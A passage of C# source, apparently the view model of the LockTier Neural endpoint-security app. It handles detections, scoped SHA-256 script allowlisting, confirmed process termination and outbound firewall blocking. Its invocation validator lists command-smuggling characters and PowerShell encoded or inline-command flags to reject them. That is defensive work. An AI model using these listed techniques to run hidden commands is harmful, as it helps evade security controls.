    public ObservableCollection<NeuralFindingRow> Findings { get; } = [];

    public ObservableCollection<NeuralFindingRow> FilteredFindings { get; } = [];

    public ObservableCollection<NeuralScoredEventRow> RecentScoredEvents { get; } = [];

    public ObservableCollection<NeuralTrackedEntityRow> TrackedEntities { get; } = [];

    public ObservableCollection<string> AllowlistedApps { get; } = [];

    public IReadOnlyList<string> Filters { get; } = ["All", "High-Conf", "Advisory"];

    [ObservableProperty]
    private string _activeActivityTab = "Detections";

    [ObservableProperty]
    private NeuralScoredEventRow? _selectedScoredEvent;

    [ObservableProperty]
    private NeuralTrackedEntityRow? _selectedTrackedEntity;

    partial void OnSelectedScoredEventChanged(NeuralScoredEventRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedScoredEvent));
        OnPropertyChanged(nameof(SelectedScoredEventExplanationText));
        HasCopyStatus = false;
    }

    partial void OnSelectedTrackedEntityChanged(NeuralTrackedEntityRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedTrackedEntity));
        OnPropertyChanged(nameof(SelectedTrackedEntityExplanationText));
        HasCopyStatus = false;
    }

    public bool HasSelectedScoredEvent => SelectedScoredEvent is not null;

    public bool HasSelectedTrackedEntity => SelectedTrackedEntity is not null;

    public string SelectedScoredEventExplanationText => SelectedScoredEvent is null
        ? string.Empty
        : SelectedScoredEvent.IsClear
            ? $"LockTier Neural inspected this {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} activity from '{SelectedScoredEvent.AppFamily}' locally on your CPU in {SelectedScoredEvent.LatencyText} and confirmed normal, benign behavior. No action needed."
            : SelectedScoredEvent.HighConfidence
                ? $"This {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} event crossed LockTier Neural's high-confidence alert threshold ({SelectedScoredEvent.ScoreText}). Review it in the Detections tab or mark '{SelectedScoredEvent.AppFamily}' benign if expected."
                : $"This {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} event raised a low-priority advisory review signal ({SelectedScoredEvent.ScoreText}). Nothing was terminated automatically — allowlist '{SelectedScoredEvent.AppFamily}' if this is expected behavior.";

    public string SelectedTrackedEntityExplanationText => SelectedTrackedEntity is null
        ? string.Empty
        : SelectedTrackedEntity.IsClear
            ? $"'{SelectedTrackedEntity.AppFamily}' is tracked in LockTier Neural's bounded local session memory ({SelectedTrackedEntity.EventsCountText} inspected, peak score {SelectedTrackedEntity.MaxScoreText}). All observed activity on {SelectedTrackedEntity.LastSurfaceLabel} has been benign."
            : $"'{SelectedTrackedEntity.AppFamily}' is tracked in local session memory ({SelectedTrackedEntity.EventsCountText} inspected, peak score {SelectedTrackedEntity.MaxScoreText}) and triggered at least one advisory or alert during this session. Inspect details in Detections or allowlist if trusted.";

    partial void OnActiveActivityTabChanged(string value)
    {
        OnPropertyChanged(nameof(IsDetectionsTab));
        OnPropertyChanged(nameof(IsScoredEventsTab));
        OnPropertyChanged(nameof(IsTrackedEntitiesTab));
        OnPropertyChanged(nameof(ActivitySectionTitle));
        OnPropertyChanged(nameof(ActivitySectionSubtitle));
    }

    public bool IsDetectionsTab => string.Equals(ActiveActivityTab, "Detections", StringComparison.Ordinal);

    public bool IsScoredEventsTab => string.Equals(ActiveActivityTab, "ScoredEvents", StringComparison.Ordinal);

    public bool IsTrackedEntitiesTab => string.Equals(ActiveActivityTab, "TrackedEntities", StringComparison.Ordinal);

    public bool HasRecentScoredEvents => RecentScoredEvents.Count > 0;

    public bool HasNoRecentScoredEvents => RecentScoredEvents.Count == 0;

    public bool HasTrackedEntities => TrackedEntities.Count > 0;

    public bool HasNoTrackedEntities => TrackedEntities.Count == 0;

    public string ScoredEventsTabLabel => RecentScoredEvents.Count > 0
        ? $"Scored Events ({RecentScoredEvents.Count})"
        : "Scored Events";

    public string TrackedEntitiesTabLabel => TrackedEntities.Count > 0
        ? $"Tracked Entities ({TrackedEntities.Count})"
        : "Tracked Entities";

    public string DetectionsTabLabel => Findings.Count > 0
        ? $"Detections ({Findings.Count})"
        : "Detections";

    public string ActivitySectionTitle => ActiveActivityTab switch
    {
        "ScoredEvents" => "Live Scored Events",
        "TrackedEntities" => "Tracked Entities",
        _ => "Behavioral Detections",
    };

    public string ActivitySectionSubtitle => ActiveActivityTab switch
    {
        "ScoredEvents" => "Latest 100 events inspected locally on your CPU (in-memory only, zero disk writes). Green CLEAR rows confirm benign apps and workflows are passing cleanly.",
        "TrackedEntities" => "Applications and processes currently tracked in Neural AI's bounded local session memory. Mark any recognized app benign with one click.",
        _ => "Multi-step stealth anomalies caught locally on your CPU. Shadow/Advisory mode never kills processes automatically — inspect, allowlist, or confirm safe quarantine with one click.",
    };

    [RelayCommand]
    private void ShowDetectionsTab() => ActiveActivityTab = "Detections";

    [RelayCommand]
    private void ShowHighConfDetections()
    {
        SelectedFilter = "High-Conf";
        ActiveActivityTab = "Detections";
    }

    [RelayCommand]
    private void ShowAdvisoryDetections()
    {
        SelectedFilter = "Advisory";
        ActiveActivityTab = "Detections";
    }

    [RelayCommand]
    private void ShowScoredEventsTab() => ActiveActivityTab = "ScoredEvents";

    [RelayCommand]
    private void ShowTrackedEntitiesTab() => ActiveActivityTab = "TrackedEntities";

    [RelayCommand]
    private async Task AllowlistEntityAsync(NeuralTrackedEntityRow? row)
    {
        if (row is null || string.IsNullOrWhiteSpace(row.AppFamily))
        {
            return;
        }

        await MarkAppBenignAndCleanUiAsync(row.AppFamily, row.EntityId).ConfigureAwait(true);
    }

    [ObservableProperty]
    private string _selectedFilter = "All";

    [ObservableProperty]
    private NeuralFindingRow? _selectedFinding;

    [ObservableProperty]
    private bool _neuralEnabled;

    [ObservableProperty]
    private bool _startWithWindows;

    [ObservableProperty]
    private bool _autoSyncModel = true;

    [ObservableProperty]
    [NotifyPropertyChangedFor(nameof(IsEdgeJudgeOn))]
    [NotifyPropertyChangedFor(nameof(IsEdgeJudgeOff))]
    private bool _edgeJudgeEnabled;

    public bool IsEdgeJudgeOn => EdgeJudgeEnabled;

    public bool IsEdgeJudgeOff => !EdgeJudgeEnabled;

    [RelayCommand]
    private void SetEdgeJudgeOn() => EdgeJudgeEnabled = true;

    [RelayCommand]
    private void SetEdgeJudgeOff() => EdgeJudgeEnabled = false;

    [ObservableProperty]
    [NotifyPropertyChangedFor(nameof(IsTextAgentOff))]
    private bool _textAgentEnabled = true;

    public bool IsTextAgentOff => !TextAgentEnabled;

    [ObservableProperty]
    [NotifyPropertyChangedFor(nameof(IsEndpointNetOff))]
    private bool _endpointNetEnabled = true;

    public bool IsEndpointNetOff => !EndpointNetEnabled;

    [ObservableProperty]
    [NotifyPropertyChangedFor(nameof(IsObserveOnlyMode))]
    private bool _autoBlockUntrustedHighConf;

    public bool IsObserveOnlyMode => !AutoBlockUntrustedHighConf;

    [ObservableProperty]
    private string _selectedSpecialistFilter = "All";

    [ObservableProperty]
    private string _searchQuery = string.Empty;

    [ObservableProperty]
    [NotifyPropertyChangedFor(nameof(IsSiemFormatOcsf))]
    [NotifyPropertyChangedFor(nameof(IsSiemFormatOcsfV11))]
    [NotifyPropertyChangedFor(nameof(IsSiemFormatOcsfV18))]
    [NotifyPropertyChangedFor(nameof(IsSiemFormatOcsfV19))]
    [NotifyPropertyChangedFor(nameof(IsSiemFormatCef))]
    private string _siemFormat = NeuralSiemFormat.Ocsf;

    public bool IsSiemFormatOcsf => !IsSiemFormatCef;

    public bool IsSiemFormatOcsfV11 => string.Equals(NormalizeSiemFormat(SiemFormat), NeuralSiemFormat.Ocsf, StringComparison.OrdinalIgnoreCase);

    public bool IsSiemFormatOcsfV18 => string.Equals(NormalizeSiemFormat(SiemFormat), NeuralSiemFormat.OcsfV18, StringComparison.OrdinalIgnoreCase);

    public bool IsSiemFormatOcsfV19 => string.Equals(NormalizeSiemFormat(SiemFormat), NeuralSiemFormat.OcsfV19, StringComparison.OrdinalIgnoreCase);

    public bool IsSiemFormatCef => NeuralSiemFormat.IsCef(SiemFormat);

    internal static string NormalizeSiemFormat(string? format) => NeuralSiemFormat.Normalize(format);

    public IReadOnlyList<string> SpecialistFilters { get; } = ["All", "AI Agent & Text", "Endpoint & Network"];

    partial void OnTextAgentEnabledChanged(bool value)
    {
        if (!_initializing && !value && IsMdmEnforced)
        {
            _initializing = true;
            TextAgentEnabled = true;
            _initializing = false;
            _client.TextAgentEnabled = true;
            ActionStatus = "AI Agent & Text specialist is locked ON by your organization's MDM Managed Policy.";
            HasActionStatus = true;
            return;
        }

        _client.TextAgentEnabled = value;
        if (_initializing) return;
        PersistSpecialistSettings();
    }

    partial void OnEndpointNetEnabledChanged(bool value)
    {
        if (!_initializing && !value && IsMdmEnforced)
        {
            _initializing = true;
            EndpointNetEnabled = true;
            _initializing = false;
            _client.EndpointNetEnabled = true;
            ActionStatus = "Endpoint & Network specialist is locked ON by your organization's MDM Managed Policy.";
            HasActionStatus = true;
            return;
        }

        _client.EndpointNetEnabled = value;
        if (_initializing) return;
        PersistSpecialistSettings();
    }

    partial void OnAutoBlockUntrustedHighConfChanged(bool value)
    {
        if (_initializing) return;
        PersistSpecialistSettings();
    }

    partial void OnSiemFormatChanged(string value)
    {
        if (_initializing) return;
        PersistSpecialistSettings();
    }

    partial void OnSelectedSpecialistFilterChanged(string value) => RebuildFilteredFindings();
    partial void OnSearchQueryChanged(string value) => RebuildFilteredFindings();

    private void PersistSpecialistSettings()
    {
        try
        {
            if (!_settingsStore.TryLoadRaw(out var current))
            {
                if (File.Exists(_settingsStore.SettingsPath))
                {
                    return;
                }

                current = new NeuralGuardSettings();
            }

            _settingsStore.Save(current with
            {
                TextAgentEnabled = TextAgentEnabled,
                EndpointNetEnabled = EndpointNetEnabled,
                AutoBlockUntrustedHighConf = AutoBlockUntrustedHighConf,
                SiemFormat = NormalizeSiemFormat(SiemFormat),
            });
        }
        catch
        {
        }
    }

    [RelayCommand]
    private void SetTextAgentOn() => TextAgentEnabled = true;

    [RelayCommand]
    private void SetTextAgentOff() => TextAgentEnabled = false;

    [RelayCommand]
    private void SetEndpointNetOn() => EndpointNetEnabled = true;

    [RelayCommand]
    private void SetEndpointNetOff() => EndpointNetEnabled = false;

    [RelayCommand]
    private void SetObserveOnlyMode() => AutoBlockUntrustedHighConf = false;

    [RelayCommand]
    private void SetAutoBlockUntrustedMode() => AutoBlockUntrustedHighConf = true;

    [RelayCommand]
    private void SetSiemFormatOcsf() => SiemFormat = NeuralSiemFormat.Ocsf;

    [RelayCommand]
    private void SetSiemFormatOcsf18() => SiemFormat = NeuralSiemFormat.OcsfV18;

    [RelayCommand]
    private void SetSiemFormatOcsf19() => SiemFormat = NeuralSiemFormat.OcsfV19;

    [RelayCommand]
    private void SetSiemFormatCef() => SiemFormat = NeuralSiemFormat.Cef;

    [RelayCommand]
    private async Task AllowSelectedScriptSha256Async(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null || !row.CanAllowScriptSha256 || string.IsNullOrWhiteSpace(row.FilePath) || !File.Exists(row.FilePath))
        {
            ActionStatus = "This detection does not reference an existing local script (.ps1/.bat/.cmd/.sh/.py).";
            HasActionStatus = true;
            return;
        }

        if (await TryAllowScriptByPathAsync(row.FilePath, row.AppFamily).ConfigureAwait(true))
        {
            Findings.Remove(row);
            RebuildFilteredFindings();
        }
    }

    [RelayCommand]
    private async Task AllowScoredEventScriptSha256Async(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        var scriptPath = row is null ? null : TryExtractScriptFilePath(row.Detail);
        if (row is null || string.IsNullOrWhiteSpace(scriptPath) || !File.Exists(scriptPath))
        {
            ActionStatus = "This scored event does not reference an existing local script (.ps1/.bat/.cmd/.sh/.py).";
            HasActionStatus = true;
            return;
        }

        await TryAllowScriptByPathAsync(scriptPath, row.AppFamily).ConfigureAwait(true);
    }

    [RelayCommand]
    private async Task AllowTrackedEntityScriptSha256Async(NeuralTrackedEntityRow? rowParam)
    {
        var row = rowParam ?? SelectedTrackedEntity;
        if (row is null || !row.CanAllowScriptSha256 || string.IsNullOrWhiteSpace(row.AppPath) || !File.Exists(row.AppPath))
        {
            ActionStatus = "This tracked entity does not reference an existing local script (.ps1/.bat/.cmd/.sh/.py).";
            HasActionStatus = true;
            return;
        }

        await TryAllowScriptByPathAsync(row.AppPath, row.AppFamily).ConfigureAwait(true);
    }

    private async Task<bool> TryAllowScriptByPathAsync(string rawScriptPath, string appFamily)
    {
        if (NeuralGuardSettingsStore.IsMdmForceOnActive())
        {
            ActionStatus = "Scoped script allowlisting is disabled by Enterprise Managed Policy (MDM).";
            HasActionStatus = true;
            return false;
        }

        var normalizedPath = NormalizeScriptAllowlistPath(rawScriptPath);
        if (StorageSafety.IsReparsePointInPath(normalizedPath))
        {
            ActionStatus = $"Refused to allowlist script through a symlink or reparse point: '{normalizedPath}'.";
            HasActionStatus = true;
            return false;
        }

        string sha256;
        try
        {
            sha256 = ComputeFileSha256Hex(normalizedPath);
        }
        catch (Exception ex)
        {
            ActionStatus = $"Could not hash script '{normalizedPath}': {ex.Message}";
            HasActionStatus = true;
            return false;
        }

        var confirmed = await _ui.ConfirmAsync(
            "Allow this exact script (SHA-256)?",
            $"Allow ONLY this unmodified script without globally allowlisting {appFamily}:\n{normalizedPath}\nSHA-256: {sha256[..16]}…\n\nIf the script is edited later (hash changes), LockTier will immediately alert again.",
            confirmLabel: "Allow Script (SHA-256)",
            destructive: false,
            CancellationToken.None).ConfigureAwait(true);
        if (!confirmed)
        {
            return false;
        }

        SaveAllowedScriptSha256(normalizedPath, sha256);
        ActionStatus = $"Scoped allowlist saved for '{Path.GetFileName(normalizedPath)}' (sha256:{sha256[..12]}…). Global '{appFamily}' remains protected.";
        HasActionStatus = true;
        return true;
    }

    internal static string GetAllowedScriptsStorePath(string? localAppDataOverride = null)
    {
        var baseDir = !string.IsNullOrWhiteSpace(localAppDataOverride)
            ? localAppDataOverride
            : Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        if (string.IsNullOrWhiteSpace(baseDir))
        {
            baseDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), ".local", "share");
        }
        return Path.Combine(baseDir, "LockTier", "neural-allowed-scripts.json");
    }

    internal static string NormalizeScriptAllowlistPath(string path)
    {
        var full = Path.GetFullPath(path.Trim().Trim('"', '\''));
        if (OperatingSystem.IsMacOS())
        {
            if (full.StartsWith("/private/tmp/", StringComparison.Ordinal))
            {
                full = "/tmp/" + full["/private/tmp/".Length..];
            }
            else if (string.Equals(full, "/private/tmp", StringComparison.Ordinal))
            {
                full = "/tmp";
            }
            else if (full.StartsWith("/private/var/folders/", StringComparison.Ordinal))
            {
                full = "/var/folders/" + full["/private/var/folders/".Length..];
            }
        }

        return full;
    }

    internal static string ComputeFileSha256Hex(string filePath)
    {
        if (string.IsNullOrWhiteSpace(filePath) || StorageSafety.IsReparsePointInPath(filePath))
        {
            throw new IOException("Refused to hash script through a symlink or reparse point.");
        }

        using var fs = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
        return Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(fs));
    }

    internal static void SaveAllowedScriptSha256(string scriptPath, string sha256, string? localAppDataOverride = null)
    {
        if (string.IsNullOrWhiteSpace(scriptPath) || StorageSafety.IsReparsePointInPath(scriptPath))
        {
            return;
        }

        var storePath = GetAllowedScriptsStorePath(localAppDataOverride);
        var dir = Path.GetDirectoryName(storePath);
        if (string.IsNullOrWhiteSpace(dir)) return;
        if (StorageSafety.IsReparsePointInPath(dir) || StorageSafety.IsReparsePointInPath(storePath)) return;
        Directory.CreateDirectory(dir);
        if (StorageSafety.IsReparsePointInPath(dir) || StorageSafety.IsReparsePointInPath(storePath)) return;

        var map = LoadAllowedScriptsMap(localAppDataOverride);
        map[NormalizeScriptAllowlistPath(scriptPath)] = sha256.ToLowerInvariant();
        var tmp = storePath + $".{Guid.NewGuid():N}.tmp";
        try
        {
            File.WriteAllText(tmp, JsonSerializer.Serialize(map, IndentedJson), new System.Text.UTF8Encoding(false));
            File.Move(tmp, storePath, overwrite: true);
        }
        finally
        {
            try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
        }
    }

    internal static Dictionary<string, string> LoadAllowedScriptsMap(string? localAppDataOverride = null)
    {
        var storePath = GetAllowedScriptsStorePath(localAppDataOverride);
        var cmp = OperatingSystem.IsWindows() ? StringComparer.OrdinalIgnoreCase : StringComparer.Ordinal;
        if (!File.Exists(storePath) || StorageSafety.IsReparsePointInPath(storePath))
        {
            return new Dictionary<string, string>(cmp);
        }

        try
        {
            var raw = File.ReadAllText(storePath, System.Text.Encoding.UTF8);
            var parsed = JsonSerializer.Deserialize<Dictionary<string, string>>(raw);
            return parsed is null ? new Dictionary<string, string>(cmp) : new Dictionary<string, string>(parsed, cmp);
        }
        catch
        {
            return new Dictionary<string, string>(cmp);
        }
    }

    private static bool IsScriptInterpreterPath(string candidate)
    {
        var fileName = Path.GetFileName(candidate.Trim().Trim('"', '\''));
        return !string.IsNullOrWhiteSpace(fileName) && ScriptInterpreterBinaries.Contains(fileName);
    }

    internal static string? TryExtractScriptFilePath(string? text, bool requireFileExists = true)
    {
        if (string.IsNullOrWhiteSpace(text)) return null;
        try
        {
            foreach (Match m in LocalFilePathRx.Matches(text))
            {
                if (!m.Success) continue;
                var candidate = m.Groups["path"].Value.Trim().Trim('"', '\'');
                if (string.IsNullOrWhiteSpace(candidate) ||
                    IsScriptInterpreterPath(candidate) ||
                    LocalQuarantineStore.IsProtectedSystemPath(candidate) ||
                    !NeuralFindingRow.IsAllowableScriptPath(candidate))
                {
                    continue;
                }

                if (!requireFileExists || File.Exists(candidate))
                {
                    return NormalizeScriptAllowlistPath(candidate);
                }
            }
        }
        catch
        {
        }

        return null;
    }

    private static bool TryTokenizeCommandLine(string commandLine, out List<string> tokens)
    {
        tokens = new List<string>();
        var current = new System.Text.StringBuilder();
        char quote = '\0';
        var hasToken = false;

        for (var i = 0; i < commandLine.Length; i++)
        {
            var ch = commandLine[i];
            if (quote != '\0')
            {
                if (ch == quote)
                {
                    quote = '\0';
                }
                else
                {
                    current.Append(ch);
                }

                continue;
            }

            if (ch is '"' or '\'')
            {
                quote = ch;
                hasToken = true;
                continue;
            }

            if (char.IsWhiteSpace(ch))
            {
                if (hasToken)
                {
                    tokens.Add(current.ToString());
                    current.Clear();
                    hasToken = false;
                }

                continue;
            }

            current.Append(ch);
            hasToken = true;
        }

        if (quote != '\0')
        {
            // Unclosed quote -> reject as ambiguous/smuggling.
            return false;
        }

        if (hasToken)
        {
            tokens.Add(current.ToString());
        }

        return tokens.Count > 0;
    }

    private static bool ContainsCommandSmugglingTokens(string commandLine)
    {
        if (commandLine.IndexOfAny([';', '&', '|', '`', '<', '>', '#', '\r', '\n', '(', ')', '{', '}', '$', '@', '%', '^', '!']) >= 0)
        {
            return true;
        }

        return false;
    }

    internal static bool TryParseCleanDirectScriptInvocation(string? commandLine, out string? scriptPath)
    {
        scriptPath = null;
        if (string.IsNullOrWhiteSpace(commandLine))
        {
            return false;
        }

        var trimmed = NormalizeUnicodeDashes(commandLine.Trim());
        if (ContainsCommandSmugglingTokens(trimmed))
        {
            return false;
        }

        if (!TryTokenizeCommandLine(trimmed, out var tokens) || tokens.Count == 0)
        {
            return false;
        }

        // Reject any inline-execution or encoded-command flags anywhere before the script path.
        var exeSep = tokens[0].LastIndexOfAny(['\\', '/']);
        var exeName = (exeSep >= 0 ? tokens[0][(exeSep + 1)..] : tokens[0]).ToLowerInvariant();
        if (exeName is "powershell" or "powershell.exe" or "pwsh" or "pwsh.exe")
        {
            var i = 1;
            string? foundScript = null;
            while (i < tokens.Count)
            {
                var tok = tokens[i];
                var lower = tok.ToLowerInvariant();
                if (lower is "-enc" or "-encodedcommand" or "-ec" or "-command" or "-c" or "-encodedarguments" or "-ea")
                {
                    return false;
                }

                if (lower is "-noprofile" or "-nop" or "-noninteractive" or "-noni" or "-nologo" or "-noexit" or "-sta" or "-mta")
                {
                    i++;
                    continue;
                }

                if (lower is "-windowstyle" or "-w" or "-executionpolicy" or "-ep")
                {
                    if (i + 1 >= tokens.Count)
                    {
                        return false;
                    }

                    var val = tokens[i + 1].ToLowerInvariant();
                    if (lower is "-windowstyle" or "-w")
                    {
                        if (val is not ("normal" or "minimized" or "maximized" or "hidden"))
                        {
                            return false;
                        }
                    }
                    else if (val is not ("bypass" or "remotesigned" or "unrestricted" or "allsigned" or "default" or "restricted"))
                    {
                        return false;
                    }

                    i += 2;
                    continue;
                }

                if (lower is "-file" or "-f")
                {
                    if (i + 1 >= tokens.Count)
                    {
                        return false;
                    }

                    foundScript = tokens[i + 1];
                    break;
                }

                if (tok.StartsWith('-'))
                {
                    // Unknown PowerShell switch before script path -> reject.
                    return false;
                }

                // Require explicit -File / -f for PowerShell; reject positional script invocation.
                return false;
            }

            if (string.IsNullOrWhiteSpace(foundScript) || !NeuralFindingRow.IsAllowableScriptPath(foundScript))
            {
                return false;
            }

            scriptPath = foundScript;
            return true;
        }

        if (exeName is "cmd" or "cmd.exe")
        {
            var i = 1;
            var sawC = false;
            while (i < tokens.Count)
            {
                var lower = tokens[i].ToLowerInvariant();
                if (lower is "/q" or "/d" or "/s" or "/a" or "/u")
                {
                    i++;
                    continue;
                }

                if (lower is "/c")
                {
                    sawC = true;
                    i++;
                    break;
                }

                return false;
            }

            if (!sawC || i != tokens.Count - 1 || !NeuralFindingRow.IsAllowableScriptPath(tokens[i]))
            {
                return false;
            }

            scriptPath = tokens[i];
            return true;
        }

        if (exeName is "bash" or "sh" or "zsh" or "dash" or "python" or "python.exe" or "python3" or "python3.exe" or "pythonw" or "pythonw.exe")
        {
            var isPython = exeName.StartsWith("python", StringComparison.Ordinal);
            var i = 1;
            while (i < tokens.Count)
            {
                var tok = tokens[i];
                var lower = tok.ToLowerInvariant();
                if (lower is "-c" or "-e" or "-m" or "--command")
                {
                    return false;
                }

                if (isPython && lower is "-u" or "-b" or "-s" or "-i")
                {
                    i++;
                    continue;
                }

                if (tok.StartsWith('-'))
                {
                    return false;
                }

                if (!NeuralFindingRow.IsAllowableScriptPath(tok))
                {
                    return false;
                }

                scriptPath = tok;
                return true;
            }

            return false;
        }

        // Direct script invocation (e.g. C:\Scripts\run_cycle.cmd or /opt/scripts/run.sh)
        if (NeuralFindingRow.IsAllowableScriptPath(tokens[0]))
        {
            scriptPath = tokens[0];
            return true;
        }

        return false;
    }

    internal static bool IsAllowedScriptBySha256(string commandLine, string? localAppDataOverride = null)
    {
        if (NeuralGuardSettingsStore.IsMdmForceOnActive()) return false;
        if (string.IsNullOrWhiteSpace(commandLine)) return false;
        if (!TryParseCleanDirectScriptInvocation(commandLine, out var candidate) ||
            string.IsNullOrWhiteSpace(candidate) ||
            !Path.IsPathFullyQualified(candidate) ||
            !NeuralFindingRow.IsAllowableScriptPath(candidate) ||
            LocalQuarantineStore.IsProtectedSystemPath(candidate) ||
            !File.Exists(candidate) ||
            StorageSafety.IsReparsePointInPath(candidate))
        {
            return false;
        }

        var map = LoadAllowedScriptsMap(localAppDataOverride);
        if (map.Count == 0) return false;

        var normalized = NormalizeScriptAllowlistPath(candidate);
        if (!map.TryGetValue(normalized, out var expectedSha) || string.IsNullOrWhiteSpace(expectedSha))
        {
            return false;
        }

        try
        {
            var liveSha = ComputeFileSha256Hex(normalized);
            return string.Equals(liveSha, expectedSha, StringComparison.OrdinalIgnoreCase);
        }
        catch
        {
            return false;
        }
    }

    internal static (bool Allowed, string? RefusalReason) ValidateKillTarget(
        int pid,
        string? recordedProcessName,
        DateTimeOffset? recordedStartTimeUtc,
        string? liveProcessName,
        string? liveProcessPath,
        DateTimeOffset? liveStartTimeUtc)
    {
        if (pid <= 4)
        {
            return (false, $"Refused to terminate protected OS/kernel PID {pid}.");
        }

        if (LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(liveProcessPath, pid) ||
            (string.IsNullOrWhiteSpace(liveProcessPath) && IsKnownLockTierProcessName(liveProcessName)) ||
            LockTier.Core.Protection.ProtectedProcesses.IsCriticalSystemProcess(liveProcessName ?? string.Empty, liveProcessPath))
        {
            return (false, $"Refused to terminate protected system or LockTier process '{liveProcessName}' (PID {pid}).");
        }

        var recordedNorm = NormalizeProcessFamily(recordedProcessName ?? string.Empty);
        var liveNorm = NormalizeProcessFamily(liveProcessName ?? string.Empty);
        if (!string.IsNullOrWhiteSpace(recordedNorm) &&
            !string.Equals(recordedNorm, "unknown", StringComparison.OrdinalIgnoreCase) &&
            !string.Equals(recordedNorm, liveNorm, StringComparison.OrdinalIgnoreCase))
        {
            return (false, $"Refused to kill PID {pid}: PID was reused by a different process ('{liveNorm}' instead of '{recordedNorm}').");
        }

        if (!recordedStartTimeUtc.HasValue || !liveStartTimeUtc.HasValue)
        {
            return (false, $"Refused to kill PID {pid}: could not verify process start time against recorded identity (PID-reuse protection).");
        }

        var driftSeconds = Math.Abs((liveStartTimeUtc.Value - recordedStartTimeUtc.Value).TotalSeconds);
        if (driftSeconds > 2.0)
        {
            return (false, $"Refused to kill PID {pid}: process start time changed by {driftSeconds:0.0}s (PID was reused).");
        }

        return (true, null);
    }

    [RelayCommand]
    private async Task KillFindingProcessAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null || row.ProcessId is not > 0)
        {
            ActionStatus = "No live PID is associated with this detection.";
            HasActionStatus = true;
            return;
        }

        if (!row.CanKillProcess || row.ProcessId.Value <= 4)
        {
            ActionStatus = $"Refused to terminate protected system or LockTier process '{row.AppFamily}' (PID {row.ProcessId}).";
            HasActionStatus = true;
            return;
        }

        var confirmed = await _ui.ConfirmAsync(
            "Terminate suspicious process?",
            $"Terminate '{row.AppFamily}' (PID {row.ProcessId})?\nPath: {row.AppPath ?? "unknown"}\n\nThis stops the running process immediately without quarantining system binaries.",
            confirmLabel: $"Kill PID {row.ProcessId}",
            destructive: true,
            CancellationToken.None).ConfigureAwait(true);
        if (!confirmed)
        {
            return;
        }

        try
        {
            using var proc = System.Diagnostics.Process.GetProcessById(row.ProcessId.Value);
            string? livePath = null;
            try
            {
                livePath = proc.MainModule?.FileName;
            }
            catch
            {
            }

            DateTimeOffset? liveStartUtc = null;
            try
            {
                liveStartUtc = new DateTimeOffset(proc.StartTime.ToUniversalTime(), TimeSpan.Zero);
            }
            catch
            {
            }

            var (allowed, refusal) = ValidateKillTarget(
                row.ProcessId.Value,
                row.RecordedProcessName ?? row.AppFamily,
                row.ProcessStartTimeUtc,
                proc.ProcessName,
                livePath,
                liveStartUtc);
            if (!allowed)
            {
                ActionStatus = refusal ?? $"Refused to terminate PID {row.ProcessId} due to PID-reuse safety check.";
                HasActionStatus = true;
                return;
            }

            proc.Kill(entireProcessTree: true);
            ActionStatus = $"Terminated '{row.AppFamily}' (PID {row.ProcessId}) and its child process tree.";
            HasActionStatus = true;
        }
        catch (ArgumentException)
        {
            ActionStatus = $"Process PID {row.ProcessId} ({row.AppFamily}) has already exited.";
            HasActionStatus = true;
        }
        catch (Exception ex)
        {
            ActionStatus = $"Could not terminate PID {row.ProcessId}: {ex.Message}";
            HasActionStatus = true;
        }
    }

    [RelayCommand]
    private async Task BlockFindingOutboundAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null || string.IsNullOrWhiteSpace(row.AppPath))
        {
            ActionStatus = "No executable path is associated with this detection for an outbound firewall rule.";
            HasActionStatus = true;
            return;
        }

        if (!row.CanBlockOutbound)
        {
            ActionStatus = $"Refused to block protected OS or LockTier binary '{row.AppFamily}'.";
            HasActionStatus = true;
            return;
        }

        var isInterpreter = row.AppFamily is "powershell" or "pwsh" or "cmd" or "python" or "python3" or "node" or "bash";
        var extraWarn = isInterpreter
            ? "\n\nWARNING: This is a system/developer interpreter. Blocking its outbound traffic may affect scripts and dev tools."
            : string.Empty;

        var confirmed = await _ui.ConfirmAsync(
            "Block outbound network traffic?",
            $"Create a Layer 01 outbound firewall BLOCK rule for:\n{row.AppPath}{extraWarn}",
            confirmLabel: "Block Outbound",
            destructive: true,
            CancellationToken.None).ConfigureAwait(true);
        if (!confirmed)
        {
            return;
        }

        if (_blockOutboundApp is not null)
        {
            var ok = await _blockOutboundApp(row.AppPath).ConfigureAwait(true);
            ActionStatus = ok
                ? $"Layer 01 outbound firewall BLOCK applied for '{row.AppFamily}' ({row.AppPath})."
                : $"Firewall rule request for '{row.AppPath}' could not be applied (check service status).";
        }
        else
        {
            ActionStatus = $"Open Firewall -> Apps to apply an outbound block rule for '{row.AppPath}'.";
        }
        HasActionStatus = true;
    }

    [RelayCommand]
    private async Task DeepScanFindingBinaryAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        var targetPath = row?.FilePath ?? row?.AppPath;
        if (string.IsNullOrWhiteSpace(targetPath) || !File.Exists(targetPath))
        {
            ActionStatus = "No existing local binary path is available to deep-scan for this detection.";
            HasActionStatus = true;
            return;
        }

        if (StorageSafety.IsReparsePointInPath(targetPath))
        {
            ActionStatus = $"Refused to deep-scan symlink or reparse point: '{targetPath}'.";
            HasActionStatus = true;
            return;
        }

        if (_deepScanContextHandler is not null)
        {
            _deepScanContextHandler(
                targetPath,
                row?.ProcessId,
                row?.RecordedProcessName ?? row?.AppFamily,
                row?.EntityId,
                row?.ProcessStartTimeUtc?.UtcDateTime);
            ActionStatus = $"Opened Deep Scanner for '{Path.GetFileName(targetPath)}'.";
            HasActionStatus = true;
            return;
        }

        if (_deepScanHandler is not null)
        {
            await _deepScanHandler(targetPath).ConfigureAwait(true);
            ActionStatus = $"Opened Deep Scanner for '{Path.GetFileName(targetPath)}'.";
            HasActionStatus = true;
            return;
        }

        var summary = await Task.Run(() =>
        {
